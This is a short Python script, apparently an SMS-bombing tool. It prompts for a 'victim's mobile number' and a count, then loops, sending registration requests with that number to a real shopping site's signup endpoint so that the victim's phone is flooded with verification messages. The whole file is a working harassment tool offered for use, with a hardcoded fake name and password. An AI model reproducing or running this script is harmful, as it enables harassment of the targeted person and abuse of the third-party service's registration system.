import requests
from requests.structures import CaseInsensitiveDict

number = str(input("ENTER THE VICTIM'S MOBILE NUMBER: "))
amount = int(input("ENTER THE AMOUNT OF REQUESTS: "))
url = "https://runofresh.com/auth/register/"

headers = CaseInsensitiveDict()
headers["Content-Type"] = "application/json"

for i in range(amount):
    data = f"""
    {{
      "name": "SUPARI",
      "phone": "{number}",
      "password": "Clown80990@",
      "type": "register"
    }}
    """
    resp = requests.post(url, headers=headers, data=data)
    print(str(i + 1) + " Request Sent, Status Code: " + str(resp.status_code))
